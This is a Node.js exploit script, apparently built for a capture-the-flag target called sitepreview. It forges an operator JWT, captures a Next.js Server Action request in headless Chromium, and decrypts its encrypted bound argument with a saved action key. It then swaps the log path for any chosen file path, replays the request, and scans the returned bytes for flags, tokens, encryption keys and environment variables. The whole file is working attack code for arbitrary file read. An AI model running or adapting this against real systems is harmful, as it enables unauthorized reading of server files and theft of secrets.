import { readFile, writeFile } from 'node:fs/promises'
import { readFileSync } from 'node:fs'
import crypto from 'node:crypto'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import puppeteer from 'puppeteer-core'

const workspaceDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
const secretDir = path.join(workspaceDir, '.ctf-secrets')
const origin = process.env.APP_ORIGIN || 'http://localhost:13000'
const targetPath = process.argv[2]
if (!targetPath || process.argv.length > 3) throw new Error('Usage: node tools/read_action_file.mjs <remote-path>')

function b64url(value) {
	return Buffer.from(value).toString('base64url')
}

function operatorToken() {
	const header = b64url(JSON.stringify({ alg: 'RS256', typ: 'JWT' }))
	const payload = b64url(JSON.stringify({ role: 'operator', iss: 'sitepreview', aud: 'sitepreview' }))
	const signingInput = `${header}.${payload}`
	const signature = crypto
		.sign('RSA-SHA256', Buffer.from(signingInput), readFileSync(path.join(secretDir, 'operator-private.pem')))
		.toString('base64url')
	return `${signingInput}.${signature}`
}

function tryDecryptBound(value, key) {
	const encoded = Buffer.from(value, 'base64')
	const tagLength = 16
	for (const ivLength of [16, 12]) {
		if (encoded.length <= ivLength + tagLength) continue
		try {
			const decipher = crypto.createDecipheriv('aes-256-gcm', key, encoded.subarray(0, ivLength))
			decipher.setAuthTag(encoded.subarray(-tagLength))
			return Buffer.concat([
				decipher.update(encoded.subarray(ivLength, -tagLength)),
				decipher.final()
			])
		} catch {
			// Try the other common GCM IV length.
		}
	}
	return null
}

function parseMultipart(body, boundary) {
	const escapedBoundary = boundary.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
	const match = body.match(new RegExp(`name="1"\\r?\\n\\r?\\n([\\s\\S]*?)\\r?\\n--${escapedBoundary}`))
	if (!match) throw new Error('bound action field not found')
	return match[1]
}

function encryptBound(plain, key) {
	const iv = crypto.randomBytes(16)
	const cipher = crypto.createCipheriv('aes-256-gcm', key, iv)
	const ciphertext = Buffer.concat([cipher.update(plain), cipher.final()])
	return Buffer.concat([iv, ciphertext, cipher.getAuthTag()]).toString('base64')
}

function forgeActionRequest(captured, key) {
	const boundary = captured.headers['content-type'].match(/boundary=([^;]+)/)?.[1]
	if (!boundary) throw new Error('multipart boundary not found')
	const originalBound = parseMultipart(captured.body, boundary)
	const plain = tryDecryptBound(originalBound, key)
	if (!plain) throw new Error('could not decrypt the captured action payload')
	const originalPath = Buffer.from('/app/log/capture.log')
	const offset = plain.indexOf(originalPath)
	if (offset < 0) throw new Error('captured action did not contain the expected log path')
	const replacement = Buffer.from(targetPath)
	const rebound = Buffer.concat([
		plain.subarray(0, offset),
		replacement,
		plain.subarray(offset + originalPath.length)
	])
	return {
		body: captured.body.replace(originalBound, JSON.stringify(encryptBound(rebound, key))),
		plainLength: plain.length
	}
}

function extractByteArrays(responseText) {
	const candidates = []
	const pattern = /"data"\s*:\s*\[([0-9,\s]+)\]/g
	for (const match of responseText.matchAll(pattern)) {
		const bytes = Buffer.from(JSON.parse(`[${match[1]}]`))
		if (bytes.length) candidates.push(bytes)
	}
	return candidates.sort((a, b) => b.length - a.length)
}

function summarize(bytes) {
	const text = new TextDecoder().decode(bytes)
	const markers = [
		'flag{', 'ctf{', 'FLAG=', 'CHALLENGE', 'child_process', 'execSync', 'spawnSync',
		'REVIEWER_TOKEN', 'OPERATOR_TOKEN', 'NEXT_SERVER_ACTIONS_ENCRYPTION_KEY', 'NODE_OPTIONS',
		'node:fs', 'readFile', 'eval(', 'new Function', 'prototype', 'exec(', 'spawn(', 'shell:'
	].filter(marker => text.includes(marker))
	const markerContexts = markers.map(marker => {
		const offset = text.indexOf(marker)
		return `${marker}: ${text.slice(Math.max(0, offset - 100), offset + marker.length + 180).replace(/[^\x20-\x7e\n\r\t]/g, '·')}`
	})
	const envEntries = text.includes('=') && text.includes('\0')
		? text.split('\0').filter(Boolean).map(entry => {
			const index = entry.indexOf('=')
			return index < 0 ? entry : `${entry.slice(0, index)}=<${entry.length - index - 1} bytes>`
		})
		: undefined
	return {
		bytes: bytes.length,
		markers,
		markerContexts,
		environmentNames: envEntries,
		printablePrefix: text.slice(0, 800).replace(/[^\x20-\x7e\n\r\t]/g, '·')
	}
}

const savedKey = (await readFile(path.join(secretDir, 'server-action-key.b64'), 'utf8')).trim()
const manifestKey = Buffer.from(savedKey, 'base64')
if (manifestKey.length !== 32) throw new Error('saved Server Action key has an invalid length')

const browser = await puppeteer.launch({
	executablePath: '/usr/sbin/chromium',
	headless: 'new',
	args: ['--no-sandbox', '--disable-dev-shm-usage']
})
const page = await browser.newPage()
await page.setCookie({ name: 'token', value: operatorToken(), url: origin })

let captured
await page.setRequestInterception(true)
page.on('request', request => {
	void (async () => {
		if (request.method() !== 'POST' || !request.headers()['next-action']) {
			await request.continue()
			return
		}
		captured = { url: request.url(), headers: request.headers(), body: request.postData() || '' }
		await request.continue()
	})().catch(async error => {
		console.error(error instanceof Error ? error.message : String(error))
		try { await request.abort() } catch {}
	})
})

await page.goto(`${origin}/settings`, { waitUntil: 'networkidle2' })
const clicked = await page.evaluate(() => {
	const button = [...document.querySelectorAll('sp-button')]
		.find(element => /^(Show log|Refresh log)$/i.test(element.textContent.trim()))
	if (!button) return false
	button.click()
	return true
})
if (!clicked) throw new Error('Show log button not found')
await new Promise(resolve => setTimeout(resolve, 1800))
if (!captured) throw new Error('Server Action request was not captured')

const forged = forgeActionRequest(captured, manifestKey)
const actionHeaders = {}
for (const name of ['accept', 'content-type', 'next-action', 'next-router-state-tree', 'next-url', 'rsc']) {
	if (captured.headers[name]) actionHeaders[name] = captured.headers[name]
}
const result = await page.evaluate(async ({ url, headers, body }) => {
	const response = await fetch(url, {
		method: 'POST',
		headers,
		body,
		credentials: 'include',
		cache: 'no-store',
		referrer: `${location.origin}/settings`
	})
	return { status: response.status, text: await response.text() }
}, { url: captured.url, headers: actionHeaders, body: forged.body })

const arrays = extractByteArrays(result.text)
if (process.env.ACTION_SAVE && arrays[0]) await writeFile(process.env.ACTION_SAVE, arrays[0])
console.log(JSON.stringify({
	targetPath,
	httpStatus: result.status,
	responseLength: result.text.length,
	boundPlainLength: forged.plainLength,
	byteArrayLengths: arrays.map(value => value.length),
	savedTo: process.env.ACTION_SAVE && arrays[0] ? process.env.ACTION_SAVE : undefined,
	result: arrays[0] ? summarize(arrays[0]) : { responsePrefix: result.text.slice(0, 600).replace(/\s+/g, ' ') }
}, null, 2))

await browser.close()
